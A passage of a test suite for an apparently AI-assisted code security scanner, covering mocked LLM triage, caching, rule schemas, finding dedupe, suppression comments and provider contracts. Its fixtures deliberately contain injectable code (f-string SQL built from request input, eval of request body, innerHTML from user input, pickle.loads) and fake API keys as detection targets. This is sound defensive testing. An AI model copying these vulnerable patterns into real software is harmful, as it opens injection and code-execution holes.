    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-ai-rev-'));
    const outDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-ai-rev-out-'));

    const seenBodies = [];
    const mockServer = http.createServer((req, res) => {
      let body = '';
      req.on('data', chunk => { body += chunk; });
      req.on('end', () => {
        seenBodies.push(body);
        const parsed = JSON.parse(body || '{}');
        const userMsg = parsed.messages?.find(m => m.role === 'user')?.content || '';

        let reply;
        if (userMsg.includes('Analyze these') && userMsg.includes('findingId')) {
          const jsonPart = userMsg.slice(userMsg.indexOf('Findings:\n') + 'Findings:\n'.length);
          const items = JSON.parse(jsonPart);
          reply = JSON.stringify(items.map(it => ({
            findingId: it.findingId,
            tainted: false,
            sanitized: true,
            exploitability: 'false_positive',
            reasoning: 'Verified static demo false positive by deep analysis',
          })));
        } else if (userMsg.includes('Review these')) {
          reply = JSON.stringify([{
            file: 'rag_worker.py',
            line: 4,
            severity: 'high',
            cwe: 'CWE-284',
            owasp: 'LLM08:2025',
            title: 'Cross-tenant retrieval lacks authorization guard',
            description: 'Retrieved vector store records are returned directly without verifying caller workspace_id.',
            fix: 'Pass tenant/workspace filter metadata into retrieval and validate caller claims.',
          }]);
        } else {
          const m = userMsg.match(/ID:\s*([^\n]+)/g) || [];
          reply = JSON.stringify(m.map(line => ({
            id: line.replace(/^ID:\s*/, '').trim(),
            classification: 'TRUE_POSITIVE',
            reason: 'Confirmed by mock review',
            fix: 'Apply safeguard',
          })));
        }

        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({
          choices: [{ message: { content: reply } }],
        }));
      });
    });

    await new Promise(resolve => mockServer.listen(0, '127.0.0.1', resolve));
    const port = mockServer.address().port;

    try {
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'ai-rev-fixture' }));
      fs.writeFileSync(path.join(dir, 'rag_worker.py'), [
        'from openai import OpenAI',
        'from flask import request',
        'import sqlite3',
        'def run_worker(cursor):',
        '    q = request.args.get("q")',
        '    cursor.execute(f"SELECT * FROM docs WHERE id = {q}")',
        '    return OpenAI(api_key="demo", max_tokens=128, timeout=5)',
        'API_KEY = "sk-REVTESTSECRET1234567890"',
      ].join('\n'));

      const { stdout } = await execFileAsync(process.execPath, [
        CLI_ENTRY, 'scan', 'full', dir, '--json', '--no-deps', '--no-cache',
        '--deep', '--review',
        '--provider', 'openai', '--model', 'mock-model',
        '--base-url', `http://127.0.0.1:${port}/v1/chat/completions`,
        '--out-dir', outDir,
      ], {
        cwd: ROOT,
        env: { ...process.env, OPENAI_API_KEY: 'sk-test-mock-key-only' },
        maxBuffer: 16 * 1024 * 1024,
      });

      const report = JSON.parse(stdout);
      assert.equal(report.aiStats.mode, 'llm');
      assert.ok(report.aiStats.reviewStats?.ran, 'expected --review stats in aiStats');
      assert.ok(report.aiStats.reviewStats.filesReviewed >= 1);
      assert.ok(report.findings.some(f => f.rule === 'AI_ARCH_REVIEW_FINDING'),
        'expected LLM whole-file review finding in report');
      // METH-02 default (advisory-only): DeepAnalyzer false_positive verdicts
      // annotate and RETAIN the deterministic finding; nothing is suppressed.
      assert.ok(report.aiStats.advisoryFalsePositiveCount >= 1,
        `expected DeepAnalyzer false_positive to increment advisoryFalsePositiveCount, got ${report.aiStats.advisoryFalsePositiveCount}`);
      assert.equal(report.aiStats.suppressedFalsePositiveCount, 0,
        'default advisory mode must not suppress DeepAnalyzer-judged findings');
      assert.equal((report.aiSuppressedFindings ?? []).length, 0,
        'default advisory mode must leave aiSuppressedFindings empty');
      assert.ok(report.findings.some(f => f.aiAdvisory === 'likely_false_positive'),
        'DeepAnalyzer-judged deterministic finding must be retained with aiAdvisory annotation');
      // METH-02: the same-run LLM review finding is never submitted to the
      // classifier (its title must not appear in any classifier request).
      const classifierBodies = seenBodies.filter(b => b.includes('Classify each finding'));
      assert.ok(classifierBodies.length >= 0);
      assert.ok(!classifierBodies.join('\n').includes('Cross-tenant retrieval'),
        'LLM Whole-File Review findings must be excluded from same-run classification');

      // METH-02 opt-in (--apply-ai-fp): DeepAnalyzer false positives suppress.
      // Fresh fixture dir: run 1's verdicts were learned by SecurityMemory
      // (.praxis in `dir`), which would memory-suppress them before the
      // apply stage on a re-run of the same directory.
      const outApplyDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-ai-apply-'));
      const dir2 = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-ai-rev2-'));
      try {
        fs.writeFileSync(path.join(dir2, 'package.json'), JSON.stringify({ name: 'ai-rev-fixture' }));
        fs.copyFileSync(path.join(dir, 'rag_worker.py'), path.join(dir2, 'rag_worker.py'));
        const { stdout: applyStdout } = await execFileAsync(process.execPath, [
          CLI_ENTRY, 'scan', 'full', dir2, '--json', '--no-deps', '--no-cache',
          '--deep', '--review', '--apply-ai-fp',
          '--provider', 'openai', '--model', 'mock-model',
          '--base-url', `http://127.0.0.1:${port}/v1/chat/completions`,
          '--out-dir', outApplyDir,
        ], {
          cwd: ROOT,
          env: { ...process.env, OPENAI_API_KEY: 'sk-test-mock-key-only' },
          maxBuffer: 16 * 1024 * 1024,
        });
        const applyReport = JSON.parse(applyStdout);
        assert.ok(applyReport.aiStats.suppressedFalsePositiveCount >= 1,
          `expected --apply-ai-fp to suppress DeepAnalyzer false positives, got ${applyReport.aiStats.suppressedFalsePositiveCount}`);
        assert.ok(Array.isArray(applyReport.aiSuppressedFindings) && applyReport.aiSuppressedFindings.length >= 1,
          'expected suppressed DeepAnalyzer false positives in aiSuppressedFindings under --apply-ai-fp');
        assert.ok(applyReport.findings.some(f => f.rule === 'AI_ARCH_REVIEW_FINDING'),
          'LLM review findings are never suppressed by same-run verdicts, even under --apply-ai-fp');
      } finally {
        fs.rmSync(outApplyDir, { recursive: true, force: true });
        fs.rmSync(dir2, { recursive: true, force: true });
      }
      const reviewBodies = seenBodies.filter(b => b.includes('Review these'));
      assert.ok(reviewBodies.length >= 1, 'expected at least one whole-file review request');
      assert.ok(!reviewBodies.join('\n').includes('sk-REVTESTSECRET1234567890'),
        'whole-file review must redact credential-shaped values before sending snippets to the LLM');
    } finally {
      mockServer.close();
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });

  it('CORE-08: scan ai --deep second run makes zero LLM calls (deep + classifier cache)', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-ai-cache-'));
    const outDir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-ai-cache-out-'));
    let requestCount = 0;
    const mockServer = http.createServer((req, res) => {
      let body = '';
      req.on('data', chunk => { body += chunk; });
      req.on('end', () => {
        requestCount++;
        const parsed = JSON.parse(body || '{}');
        const userMsg = parsed.messages?.find(m => m.role === 'user')?.content || '';
        let reply;
        if (userMsg.includes('Analyze these') && userMsg.includes('findingId')) {
          const jsonPart = userMsg.slice(userMsg.indexOf('Findings:\n') + 'Findings:\n'.length);
          const items = JSON.parse(jsonPart);
          reply = JSON.stringify(items.map(it => ({
            findingId: it.findingId,
            tainted: false,
            sanitized: true,
            exploitability: 'false_positive',
            reasoning: 'Cached deep verdict fixture',
          })));
        } else {
          const jsonStart = userMsg.indexOf('Findings:\n');
          let items = [];
          if (jsonStart >= 0) {
            try { items = JSON.parse(userMsg.slice(jsonStart + 'Findings:\n'.length)); } catch { items = []; }
          }
          reply = JSON.stringify(items.map(it => ({
            id: it.id,
            classification: 'TRUE_POSITIVE',
            reason: 'Confirmed by mock cache test',
            fix: 'Apply safeguard',
          })));
        }
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ message: { content: reply } }] }));
      });
    });
    await new Promise(resolve => mockServer.listen(0, '127.0.0.1', resolve));
    const port = mockServer.address().port;
    const runScanAi = async () => {
      try {
        const { stdout } = await execFileAsync(process.execPath, [
          CLI_ENTRY, 'scan', 'ai', dir, '--json', '--no-deps',
          '--deep',
          '--provider', 'openai', '--model', 'mock-model',
          '--base-url', `http://127.0.0.1:${port}/v1/chat/completions`,
          '--out-dir', outDir,
        ], {
          cwd: ROOT,
          env: { ...process.env, OPENAI_API_KEY: 'sk-test-mock-key-only' },
          maxBuffer: 16 * 1024 * 1024,
        });
        return stdout;
      } catch (err) {
        return err.stdout || '';
      }
    };
    try {
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'ai-cache-fixture' }));
      fs.writeFileSync(path.join(dir, 'worker.py'), [
        'from flask import request',
        'import sqlite3',
        'def run_worker(cursor):',
        '    q = request.args.get("q")',
        '    cursor.execute(f"SELECT * FROM docs WHERE id = {q}")',
      ].join('\n'));

      const firstOut = await runScanAi();
      const firstReport = JSON.parse(firstOut);
      assert.ok(requestCount > 0, `first run must call the LLM (got ${requestCount})`);
      assert.equal(firstReport.aiStats.mode, 'llm');

      const countAfterFirst = requestCount;
      const secondOut = await runScanAi();
      const secondReport = JSON.parse(secondOut);
      assert.equal(requestCount, countAfterFirst, `second run must make zero LLM calls (deep cache + classifier cache), made ${requestCount - countAfterFirst} more`);
      assert.equal(secondReport.aiStats.mode, 'llm');
      assert.ok(secondReport.aiStats.cachedCount >= 1, `expected classifier cachedCount >= 1 on second run, got ${secondReport.aiStats.cachedCount}`);
    } finally {
      mockServer.close();
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(outDir, { recursive: true, force: true });
    }
  });
});

// =============================================================================
// Canonical rule schema (CODE-06)
// =============================================================================

describe('canonical rule schema (CODE-06)', async () => {
  const { validateRuleRecord, BaseAgent } = await import('../agents/base-agent.js');
  const patterns = await import('../utils/patterns.js');

  it('patterns.js tables are canonical (DES-06: secrets only, agents own code families)', () => {
    assert.equal(patterns.SECURITY_PATTERNS, undefined, 'SECURITY_PATTERNS duplicates must stay deleted (DES-06)');
    for (const [name, table] of [['SECRET_PATTERNS', patterns.SECRET_PATTERNS]]) {
      assert.ok(table.length > 0, `${name} must not be empty`);
      for (const entry of table) {
        assert.doesNotThrow(() => validateRuleRecord(entry, name), `${name}: ${entry.rule}`);
        assert.equal(entry.pattern, undefined, `${name}: ${entry.rule} still carries the legacy pattern field`);
        assert.equal(entry.name, undefined, `${name}: ${entry.rule} still carries the legacy name field`);
      }
    }
  });

  it('validator rejects legacy variants', () => {
    assert.throws(() => validateRuleRecord({ rule: 'X', title: 'X', pattern: /x/ }, 't'), /RegExp/);
    assert.throws(() => validateRuleRecord({ rule: 'X', title: 'X', regex: 'x' }, 't'), /RegExp/);
    assert.throws(() => validateRuleRecord({ title: 'X', regex: /x/ }, 't'), /"rule"/);
    assert.throws(() => validateRuleRecord({ rule: 'X', title: 'X', regex: /x/, severity: 'severe' }, 't'), /invalid severity/);
  });

  it('scanFileWithPatterns fails fast on non-canonical entries', () => {
    const agent = new BaseAgent('SchemaProbe', 'probe', 'injection');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-schema-'));
    try {
      const f = path.join(dir, 'a.js');
      fs.writeFileSync(f, 'eval(x);\n');
      assert.throws(
        () => agent.scanFileWithPatterns(f, [{ rule: 'X', title: 'X', pattern: /eval/ }]),
        /Non-canonical/,
      );
      const findings = agent.scanFileWithPatterns(f, [{ rule: 'PROBE_EVAL', title: 'eval', regex: /eval\(/, severity: 'high' }]);
      assert.equal(findings.length, 1);
      assert.equal(findings[0].matched, 'eval(');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('portable export remains 441 valid rules with stable ids (DES-06: agent-owned code families, patterns.js secrets only; +CONFIG_PATTERNS in v2.0.1)', async () => {
    const { collectPortableRules } = await import('../utils/rule-registry.js');
    const { rules, errors } = await collectPortableRules();
    assert.equal(errors.length, 0);
    assert.equal(rules.length, 441);
    assert.ok(rules.some(r => r.id === 'AWS_ACCESS_KEY_ID'), 'patterns.js portable id slug changed');
    assert.ok(rules.every(r => r.id && r.title), 'normalized rule missing id/title');
  });
});

// =============================================================================
// Canonical categories & standards tags (DES-05)
// =============================================================================

describe('canonical categories & standards tags (DES-05)', async () => {
  const { createFinding, LEGAL_FINDING_CATEGORIES, CANONICAL_CATEGORIES } = await import('../agents/base-agent.js');
  const { ScoringEngine } = await import('../agents/scoring-engine.js');
  const { buildOrchestrator } = await import('../agents/index.js');
  const base = { file: 'x.js', line: 1, severity: 'high', rule: 'PROBE', title: 'probe' };

  it('every built-in agent category is legal and resolvable', () => {
    const engine = new ScoringEngine();
    for (const agent of buildOrchestrator().agents) {
      assert.ok(LEGAL_FINDING_CATEGORIES.includes(agent.category), `${agent.name} category "${agent.category}" is not in the legal enum`);
      assert.doesNotThrow(() => engine.resolveCategory(agent.category), `${agent.name} category must resolve`);
      assert.doesNotThrow(
        () => createFinding({ ...base, category: agent.category }),
        `${agent.name} category must be accepted by createFinding`,
      );
    }
  });

  it('createFinding rejects unknown categories and malformed tags', () => {
    assert.throws(() => createFinding({ ...base, category: 'bogus-category' }), /unknown category/);
    assert.throws(() => createFinding({ ...base, owasp: 'NOT-A-TAG' }), /invalid owasp tag/);
    assert.throws(() => createFinding({ ...base, cwe: 'CWE X' }), /invalid cwe/);
    assert.throws(() => createFinding({ ...base, severity: 'severe' }), /invalid severity/);
  });

  it('createFinding normalizes ASI hyphenation', () => {
    const f = createFinding({ ...base, owasp: 'ASI-01' });
    assert.equal(f.owasp, 'ASI01');
    assert.equal(createFinding({ ...base, owasp: 'LLM01:2025' }).owasp, 'LLM01:2025');
    assert.equal(createFinding({ ...base, owasp: 'CICD-SEC-4' }).owasp, 'CICD-SEC-4');
  });

  it('ScoringEngine resolves canonical + alias categories and rejects unknown ones', () => {
    const engine = new ScoringEngine();
    for (const cat of CANONICAL_CATEGORIES) assert.equal(engine.resolveCategory(cat), cat);
    assert.equal(engine.resolveCategory('ssrf'), 'injection');
    assert.equal(engine.resolveCategory('history'), 'secrets');
    assert.equal(engine.resolveCategory('legal'), 'config');
    assert.equal(engine.resolveCategory('recon'), null);
    assert.throws(() => engine.resolveCategory('bogus-category'), /Unknown finding category/);
  });
});

// =============================================================================
// Rule-table ownership & merge dedupe (DES-06)
// =============================================================================

describe('rule ownership & dedupe (DES-06)', async () => {
  const { deduplicateFindings } = await import('../agents/base-agent.js');
  const patterns = await import('../utils/patterns.js');

  it('patterns.js owns secrets only; code families live in agent tables', () => {
    assert.equal(patterns.SECURITY_PATTERNS, undefined);
    assert.ok(patterns.SECRET_PATTERNS.length > 0);
  });

  it('lightweight flows compose agent-owned code patterns tagged vulnerability', async () => {
    const { getLightweightCodePatterns } = await import('../utils/lightweight-patterns.js');
    const code = getLightweightCodePatterns();
    assert.ok(code.length > 50, `expected agent code tables, got ${code.length}`);
    assert.ok(code.every(p => p.category === 'vulnerability'), 'lightweight code patterns must carry the vulnerability category');
    assert.ok(code.some(p => p.rule === 'XSS_DANGEROUS_HTML'), 'InjectionTester XSS rule missing from lightweight set');
    assert.ok(code.some(p => p.rule === 'CORS_WILDCARD'), 'ConfigAuditor CORS rule missing from lightweight set');
  });

  it('deduplicateFindings collapses same file+line+CWE across rule IDs, keeps highest severity', () => {
    const out = deduplicateFindings([
      { file: 'a.js', line: 3, rule: 'XSS_INNERHTML', cwe: 'CWE-79', severity: 'medium', confidence: 'high' },
      { file: 'a.js', line: 3, rule: 'XSS_DANGEROUS_HTML', cwe: 'CWE-79', severity: 'high', confidence: 'high' },
      { file: 'a.js', line: 3, rule: 'SQL_INJECTION_RAW', cwe: 'CWE-89', severity: 'critical', confidence: 'high' },
      { file: 'a.js', line: 4, rule: 'XSS_INNERHTML', cwe: 'CWE-79', severity: 'medium', confidence: 'high' },
      { file: 'b.js', line: 3, rule: 'AWS_SECRET', severity: 'critical', confidence: 'high' },
      { file: 'b.js', line: 3, rule: 'AWS_SECRET', severity: 'critical', confidence: 'high' },
    ]);
    assert.equal(out.length, 4);
    const line3xss = out.find(f => f.file === 'a.js' && f.line === 3 && f.cwe === 'CWE-79');
    assert.equal(line3xss.rule, 'XSS_DANGEROUS_HTML', 'highest severity wins the CWE group');
  });
});

// =============================================================================
// Uniform BaseAgent I/O protections (DES-08)
// =============================================================================

describe('uniform suppression & protected reads (DES-08)', async () => {
  it('converted agents contain no raw fs.readFileSync bypasses', () => {
    const converted = [
      'endpoint-agent-abuse-agent.js',
      'ai-infra-inventory-agent.js',
      'agent-telemetry-agent.js',
      'agent-attestation-agent.js',
      'agentic-supply-chain-agent.js',
      'deep-analyzer.js',
      'verifier-agent.js',
      'stateful-watcher.js',
      'swarm-orchestrator.js',
      'llm-arch-reviewer.js',
      'governance-audits.js',
      'legal-risk-agent.js',
      'mcp-security-agent.js',
      'model-file-scanner.js',
      'recon-agent.js',
      'supply-chain-agent.js',
    ];
    for (const f of converted) {
      const src = fs.readFileSync(path.join(ROOT, 'cli', 'agents', f), 'utf8');
      assert.ok(!/fs\.readFileSync\s*\(/.test(src), `${f} still bypasses BaseAgent.readFile`);
    }
  });

  it('praxis-ignore trailing comments suppress trigger lines across the full scan', () => {
    const mkFixture = (ignored) => {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-des08-'));
      const ig = ignored ? ' // praxis-ignore' : '';
      const igPy = ignored ? ' # praxis-ignore' : '';
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'des08-fixture', version: '1.0.0' }));
      fs.writeFileSync(path.join(dir, 'app.js'), [
        `eval(req.body.code);${ig}`,
        `document.getElementById('x').innerHTML = userInput;${ig}`,
        'const key = "AKIA' + '1234567890ABCDEF";' + ig,
        '',
      ].join('\n'));
      fs.writeFileSync(path.join(dir, 'app.py'), [
        'import pickle',
        `data = pickle.loads(payload)${igPy}`,
        '',
      ].join('\n'));
      return dir;
    };

    const dirs = [];
    try {
      const plainDir = mkFixture(false); dirs.push(plainDir);
      const ignoredDir = mkFixture(true); dirs.push(ignoredDir);

      const plain = runCliJson(['scan', plainDir, '--no-ai', '--no-deps', '--json']).parsed;
      const plainFindings = plain.findings || [];
      const onLine = (fsArr, file, line) => fsArr.some(f => String(f.file).replace(/\\/g, '/').endsWith(file) && f.line === line);
      assert.ok(onLine(plainFindings, 'app.js', 1), 'fixture must trigger the eval finding without suppression');
      assert.ok(onLine(plainFindings, 'app.js', 3), 'fixture must trigger the secret finding without suppression');

      const ignored = runCliJson(['scan', ignoredDir, '--no-ai', '--no-deps', '--json']).parsed;
      const ignoredFindings = ignored.findings || [];
      assert.equal(onLine(ignoredFindings, 'app.js', 1), false, 'praxis-ignore must suppress the eval line');
      assert.equal(onLine(ignoredFindings, 'app.js', 2), false, 'praxis-ignore must suppress the innerHTML line');
      assert.equal(onLine(ignoredFindings, 'app.js', 3), false, 'praxis-ignore must suppress the secret line');
      assert.equal(onLine(ignoredFindings, 'app.py', 2), false, 'praxis-ignore must suppress the pickle line');
    } finally {
      for (const d of dirs) fs.rmSync(d, { recursive: true, force: true });
    }
  });

  it('GitHistoryScanner respects .praxisignore for diff paths', async () => {
    const { GitHistoryScanner } = await import('../agents/git-history-scanner.js');
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'praxis-githist-'));
    try {
      const git = (...args) => execFileSync('git', ['-C', dir, ...args], { encoding: 'utf8' });
      git('init', '-q');
      git('config', 'user.email', 'test@example.com');
      git('config', 'user.name', 'Test');
      const fakeKey = 'AKIA' + '1234567890ABCDEF';
      fs.writeFileSync(path.join(dir, '.praxisignore'), 'tests/\n');
      fs.mkdirSync(path.join(dir, 'src'), { recursive: true });
      fs.mkdirSync(path.join(dir, 'tests'), { recursive: true });
      fs.writeFileSync(path.join(dir, 'src', 'app.js'), `const k = "${fakeKey}";\n`);
      fs.writeFileSync(path.join(dir, 'tests', 'fake.js'), `const k = "${fakeKey}";\n`);
      git('add', '-A');
      git('commit', '-qm', 'fixture secrets');
      const findings = await new GitHistoryScanner().analyze({ rootPath: dir, files: [], recon: {}, options: {} });
      assert.ok(findings.some(f => String(f.file).replace(/\\/g, '/').endsWith('src/app.js')), 'non-ignored history secret must be found');
      assert.equal(findings.some(f => String(f.file).replace(/\\/g, '/').includes('/tests/')), false, 'praxisignored history paths must be skipped');
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });
});

// =============================================================================
// LLM provider contract matrix (DES-04)
// =============================================================================

describe('LLM provider contract (DES-04)', async () => {
  const { createProvider, autoDetectProvider } = await import('../providers/llm-provider.js');
  const realFetch = globalThis.fetch;
  let calls = [];

  function mockFetch(handler) {
    calls = [];
    globalThis.fetch = async (url, init) => {
      calls.push({ url: String(url), init });
      return handler(String(url), init || {});
    };
  }
  function restoreFetch() { globalThis.fetch = realFetch; }
  const jsonRes = (body) => ({ ok: true, status: 200, json: async () => body, text: async () => JSON.stringify(body) });
  const sentBody = (i = 0) => JSON.parse(calls[i].init.body);

  after(restoreFetch);

  it('anthropic: complete honors model override + timeout signal; structured delegates to tool-use', async () => {
    const provider = createProvider('anthropic', 'test-key', { model: 'claude-test' });
    assert.equal(provider.supportsStructuredOutput, true);
    mockFetch(() => jsonRes({ content: [{ type: 'text', text: 'hello' }] }));
    assert.equal(await provider.complete('sys', 'user'), 'hello');
    assert.equal(sentBody().model, 'claude-test');
    assert.ok(calls[0].init.signal instanceof AbortSignal, 'complete must pass an abort signal');

    mockFetch(() => jsonRes({ content: [{ type: 'tool_use', input: { results: [1, 2] } }] }));
    const structured = await provider.completeStructured('sys', 'user', { type: 'object', properties: { results: { type: 'array' } } }, { toolName: 'triage_findings' });
    assert.deepEqual(structured, { results: [1, 2] });
    assert.equal(sentBody().tools[0].name, 'triage_findings');
  });

  it('ollama: configured context window is sent as num_ctx', async () => {
    const provider = createProvider('ollama', null, { model: 'llama3.2:1b', baseUrl: 'http://127.0.0.1:9/api/chat', contextWindow: 8192 });
    mockFetch(() => jsonRes({ message: { content: 'ok' } }));
    assert.equal(await provider.complete('sys', 'user'), 'ok');
    assert.equal(sentBody().options?.num_ctx, 8192);
  });

  it('openai-compatible: empty length finish retries once with expanded max_tokens', async () => {
    const provider = createProvider('deepseek', 'test-key');
    let n = 0;
    mockFetch(() => {
      n++;
      return jsonRes(n === 1
        ? { choices: [{ message: { content: '' }, finish_reason: 'length' }] }
        : { choices: [{ message: { content: 'recovered' }, finish_reason: 'stop' }] });
    });
    assert.equal(await provider.complete('sys', 'user', { maxTokens: 1024 }), 'recovered');
    assert.equal(calls.length, 2);
    assert.ok(sentBody(1).max_tokens > sentBody(0).max_tokens, 'retry must expand max_tokens');
  });

  it('autoDetectProvider honors --local over env keys', () => {
    const p = autoDetectProvider('.', { local: true, baseUrl: 'http://127.0.0.1:9/api/chat', model: 'llama3.2:1b' });
    assert.equal(p.name, 'Ollama');
    assert.equal(p.baseUrl, 'http://127.0.0.1:9/api/chat');
  });

  it('openai: jsonMode sets response_format; structured falls back to parsed JSON with required-key validation', async () => {
    const provider = createProvider('openai', 'test-key');
    assert.equal(provider.supportsStructuredOutput, false);
    mockFetch(() => jsonRes({ choices: [{ message: { content: '{"ok":true}' } }] }));
    assert.equal(await provider.complete('sys', 'user', { jsonMode: true }), '{"ok":true}');
    assert.deepEqual(sentBody().response_format, { type: 'json_object' });
    assert.ok(calls[0].init.signal instanceof AbortSignal);

    const schema = { type: 'object', required: ['ok', 'detail'] };
    mockFetch(() => jsonRes({ choices: [{ message: { content: '{"ok":true}' } }] }));
    assert.equal(await provider.completeStructured('sys', 'user', schema), null, 'missing required key must fail validation');
    mockFetch(() => jsonRes({ choices: [{ message: { content: '{"ok":true,"detail":"x"}' } }] }));
    assert.deepEqual(await provider.completeStructured('sys', 'user', schema), { ok: true, detail: 'x' });
  });

  it('google: baseUrl override honored, jsonMode sets responseMimeType, timeout signal present', async () => {
    const provider = createProvider('google', 'test-key', { baseUrl: 'https://example.test/v1beta' });
    mockFetch(() => jsonRes({ candidates: [{ content: { parts: [{ text: 'hi' }] } }] }));
    assert.equal(await provider.complete('sys', 'user', { jsonMode: true, model: 'gemini-test' }), 'hi');
    assert.ok(calls[0].url.startsWith('https://example.test/v1beta/models/gemini-test:generateContent'), calls[0].url);
    assert.equal(sentBody().generationConfig.responseMimeType, 'application/json');
    assert.ok(calls[0].init.signal instanceof AbortSignal);
  });

  it('ollama: jsonMode sets format json; structured fallback parses text', async () => {
    const provider = createProvider('ollama', null);
    mockFetch(() => jsonRes({ message: { content: '{"a":1}' } }));
    assert.equal(await provider.complete('sys', 'user', { jsonMode: true }), '{"a":1}');
    assert.equal(sentBody().format, 'json');
    assert.deepEqual(await provider.completeStructured('sys', 'user', { type: 'object', required: ['a'] }), { a: 1 });
  });

  it('deepseek preset: structured output delegates to function calling', async () => {
    const provider = createProvider('deepseek', 'test-key');
    assert.equal(provider.supportsStructuredOutput, true);
    mockFetch(() => jsonRes({ choices: [{ message: { tool_calls: [{ function: { arguments: '{"results":[]}' } }] } }] }));
    const out = await provider.completeStructured('sys', 'user', { type: 'object', properties: { results: { type: 'array' } } }, { toolName: 'triage_findings' });
    assert.deepEqual(out, { results: [] });
    assert.equal(sentBody().tools[0].function.name, 'triage_findings');
    assert.ok(calls[0].init.signal instanceof AbortSignal);
  });

  it('classify: normalizes wrapped/single-object model responses to an array (E2E defect)', async () => {
    const provider = createProvider('openai', 'test-key');
    // normalizeClassifications shapes
    assert.deepEqual(provider.normalizeClassifications([{ id: 'a' }]), [{ id: 'a' }]);
    assert.deepEqual(provider.normalizeClassifications({ classifications: [{ id: 'a' }] }), [{ id: 'a' }]);
    assert.deepEqual(provider.normalizeClassifications({ results: [{ id: 'a' }] }), [{ id: 'a' }]);
    assert.deepEqual(provider.normalizeClassifications({ id: 'a', classification: 'REAL' }), [{ id: 'a', classification: 'REAL' }]);
    assert.deepEqual(provider.normalizeClassifications({ nope: true }), []);
    assert.deepEqual(provider.normalizeClassifications(null), []);

    const findings = [
      { file: 'a.js', line: 1, rule: 'R1', severity: 'critical', title: 't1', matched: 'x', description: 'd1' },
      { file: 'a.js', line: 2, rule: 'R2', severity: 'high', title: 't2', matched: 'y', description: 'd2' },
    ];
    // Weak model: batch prompt (2 findings) -> single verdict OBJECT with no
    // id and no classifications wrapper; single-finding prompts -> proper
    // wrapped verdict. Coverage repair must synthesize ids for both.
    mockFetch((url, init) => {
      const body = JSON.parse(init.body);
      const userText = body.messages.map(m => m.content).join('\n');
      const single = body.model && userText.includes('"line": 2') && !userText.includes('"line": 1');
      const verdict = { classification: 'REAL', reason: 'r', fix: 'f' };
      const content = single
        ? JSON.stringify({ classifications: [{ id: 'a.js:2', ...verdict }] })
        : JSON.stringify(verdict);
      return jsonRes({ choices: [{ message: { content } }] });
    });
    const out = await provider.classify(findings, {});
    assert.equal(out.length, 2, `expected coverage repair to classify both findings, got: ${JSON.stringify(out)}`);
    assert.deepEqual(out.map(r => r.id).sort(), ['a.js:1', 'a.js:2']);
    assert.ok(out.every(r => r.classification === 'REAL'));
  });
});

// =============================================================================
// Stale command references (CODE-04)
// =============================================================================

describe('command references resolve to the registry (CODE-04)', () => {
  function cliSourceFiles(dir) {
    const out = [];
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      if (entry.name === '__tests__' || entry.name === 'node_modules') continue;
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) out.push(...cliSourceFiles(full));
      else if (entry.name.endsWith('.js')) out.push(full);
    }
    return out;
  }

  it('no runtime string references a non-existent command', () => {
    const binSource = fs.readFileSync(CLI_ENTRY, 'utf8');
    const registered = new Set(['help']);
    for (const m of binSource.matchAll(/\.command\('([a-z][a-z-]*)[\s']/g)) registered.add(m[1]);
    for (const m of binSource.matchAll(/legacy\('([a-z][a-z-]*)[\s']/g)) registered.add(m[1]);

    // Only invocation-shaped lines are checked (usage comments, npx lines,
    // "Run praxis ..." hints) — English prose mentioning the product is fine.
    const INVOCATION_RE = /(?:npx\s+praxis-sec\s+|^\s*\*\s+praxis\s+|Run praxis\s+|run:\s+praxis\s+)([a-z][a-z-]*)/gm;
    const offenders = [];
    for (const file of cliSourceFiles(path.join(ROOT, 'cli'))) {
      const src = fs.readFileSync(file, 'utf8');
      for (const m of src.matchAll(INVOCATION_RE)) {
        if (!registered.has(m[1])) offenders.push(`${path.relative(ROOT, file)}: "praxis ${m[1]}"`);
      }
      for (const banned of ['praxis agent ', 'praxis team-report', 'praxis remediate', 'purge-history', '--offline']) {
        if (src.includes(banned)) offenders.push(`${path.relative(ROOT, file)}: banned stale reference "${banned.trim()}"`);
      }
    }
    assert.deepEqual(offenders, []);
  });

  it('env-template --force is a real registered option', () => {
    const binSource = fs.readFileSync(CLI_ENTRY, 'utf8');
    const fixBlock = binSource.slice(binSource.indexOf(".command('env-template')"));
    assert.ok(fixBlock.slice(0, 400).includes("'--force'"), 'fix env-template must register --force (fix.js hint promises it)');
  });

  it('reports invalid integer options as clean Commander errors', () => {
    const res = spawnSync(process.execPath, [CLI_ENTRY, 'scan', 'ai', '.', '--budget', 'nope'], { encoding: 'utf8', timeout: 30000 });
    const out = `${res.stdout || ''}\n${res.stderr || ''}`;
    assert.equal(res.status, 1, out);
    assert.match(out, /argument 'nope' is invalid/i);
    assert.match(out, /Invalid integer value for --budget/);
    assert.doesNotMatch(out, /\n\s+at\s.*:\d+:\d+/, 'must not print a stack trace');
  });

  it('removed redteam surfaces fail with clean unknown-command errors (CORE-10)', () => {
    for (const args of [['redteam', 'http://127.0.0.1:9/x'], ['red-team', '.'], ['scan', 'redteam', '.']]) {
      const res = spawnSync(process.execPath, [CLI_ENTRY, ...args], { encoding: 'utf8', timeout: 30000 });
      const out = `${res.stdout || ''}\n${res.stderr || ''}`;
      assert.notEqual(res.status, 0, `praxis ${args.join(' ')} must exit non-zero`);
